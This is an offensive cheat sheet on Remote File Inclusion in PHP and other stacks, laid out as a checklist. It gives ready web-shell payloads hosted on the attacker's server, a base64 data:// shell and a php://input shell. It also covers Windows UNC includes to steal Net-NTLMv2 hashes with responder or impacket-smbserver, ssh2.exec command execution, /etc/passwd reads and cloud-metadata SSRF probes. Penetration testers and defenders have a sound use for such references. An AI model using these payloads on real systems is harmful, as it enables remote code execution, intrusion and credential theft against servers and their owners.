# RFI & Remote Wrappers

Remote File Inclusion is LFI where the include target is a **URL**, so the executed file
comes from a server *you* control — instant RCE. It is rarer than LFI on modern PHP
because the gating ini switches default off, but it is trivial where present and lives
on in non-PHP stacks, Windows UNC, and SSRF-adjacent "fetch a URL" features.

Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal.

---

## When RFI is actually possible

PHP gates URL inclusion behind two ini switches:

| Switch | Default | Effect |
|---|---|---|
| `allow_url_fopen` | **On** | lets `fopen`/`file_get_contents`/`include` *open* `http(s)/ftp` URLs (read/SSRF) |
| `allow_url_include` | **Off** (since 5.2) | required for `include`/`require`/`data://`/`php://input` to *execute* a URL |

So on default PHP:
- `http(s)`/`ftp`/`data://` **RFI (execute)** → **blocked** (`allow_url_include=Off`).
- `http(s)` **read/SSRF** via `allow_url_fopen` → often still possible (see "SSRF" below).
- **SMB/UNC** on Windows → works regardless (it's a filesystem path, not a URL).

⚑ Always check a leaked `phpinfo()`/`.env`/`Server-Side` error for the real values —
hardened and legacy configs both exist. Non-PHP stacks (old JSP `<jsp:include>`,
ColdFusion `<cfinclude>`, SSI `<!--#include virtual="http://…"-->`, some .NET) have
their own, independently-configured RFI.

---

## 1. HTTP(S) RFI ★

Host a payload and point the include at it:
```
?page=http://‹YOUR-HOST›/shell.txt
?page=https://‹YOUR-HOST›/s.php
```
```php
# shell.txt on YOUR-HOST:
<?php system($_GET['c']); ?>
```
Then `&c=id`. ⚑ Name the hosted file so it is *not* parsed as PHP on **your** server
(use `.txt`) — you want the target to execute it, not your own host.
⚑ If a forced `.php` is appended, orphan it: `http://‹YOUR-HOST›/shell.txt?` or
`...shell.txt%23` (`04` §5).

## 2. FTP RFI

Alternate scheme when HTTP egress is filtered but `allow_url_include` is on:
```
?page=ftp://‹YOUR-HOST›/shell.txt        ?page=ftp://user:pass@‹YOUR-HOST›/shell.txt
```

## 3. `data://` and `php://input` (self-contained RFI)

No hosting needed, but both still require `allow_url_include=On`:
```
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id
?page=php://input        (POST body: <?php system($_GET['c']);?>)
```
Covered in depth in `05` §4–§5; included here because they share the RFI gate.

## 4. SMB / UNC remote include (Windows) ★

On Windows, a UNC path is a *filesystem* path, so it works even with
`allow_url_include=Off`:
```
?page=\\‹YOUR-HOST›\share\shell.php           (interpreted → RCE if the sink executes)
?page=\\‹YOUR-HOST›\share\shell.php%00        (legacy suffix cut)
```
**Two wins for one request:**
1. **RCE** if the include executes the fetched `.php`.
2. **NTLMv2 hash theft** *always* — the SMB connect leaks the web service account's
   Net-NTLMv2 hash. Capture with `responder` or `impacket-smbserver`, then crack/relay:
   ```
   impacket-smbserver share ./srv -smb2support       # or: responder -I eth0
   ```
⚑ Even a *failed* include (file not found, not executed) still produces the
authentication attempt — so UNC is worth firing at any Windows file sink for the hash
alone. Cross-ref `access-control`/relay techniques for escalation.

## 5. `ssh2://` wrapper

With the `ssh2` PECL extension loaded and credentials you have/guess:
```
ssh2.exec://user:pass@‹HOST›:22/id                 (command execution)
ssh2.sftp://user:pass@‹HOST›/etc/passwd            (remote file read)
```

## 6. RFI vs SSRF — classify and report the stronger bug

A URL-fetching parameter may do either:

| Behaviour | Bug | Report |
|---|---|---|
| Fetched content is **executed/included** | **RFI** → RCE | this skill |
| Fetched content is **returned/embedded but not run** | **SSRF** | `ssrf` skill |
| Fetch reaches internal/metadata hosts | **SSRF** (often the higher impact) | `ssrf` skill |

Test with a benign callback to your own host and watch what comes back:
```
?url=http://‹YOUR-HOST›/probe      → hit in your logs = fetch happens (SSRF at least)
?src=file:///etc/passwd            → local file returned = LFI via a fetcher
?url=http://169.254.169.254/latest/meta-data/   → cloud metadata = SSRF escalation
```
⚑ PDF/image/XML loaders that resolve `file://`/`http://` (`02` §C) are the common
overlap — a `wkhtmltopdf`/DOMPDF `<img src=file:///…>` is LFI-read *and* SSRF. Note both.

---

## RFI checklist

1. Confirm the sink *executes* (RFI) vs merely *fetches* (SSRF).
2. Check the gates: `allow_url_include` for `http/data/input`; UNC bypasses them on
   Windows.
3. Host the payload as a non-executable extension on your own box; fire the include.
4. If blocked, fall back to the no-URL RCE primitives in `05` (filter chain, logs,
   session, phar) — they don't need `allow_url_include`.
5. On Windows, always try UNC for the NTLM hash even if execution fails.

> Next: `07-interesting-files.md` for *what* to read once you have the primitive.
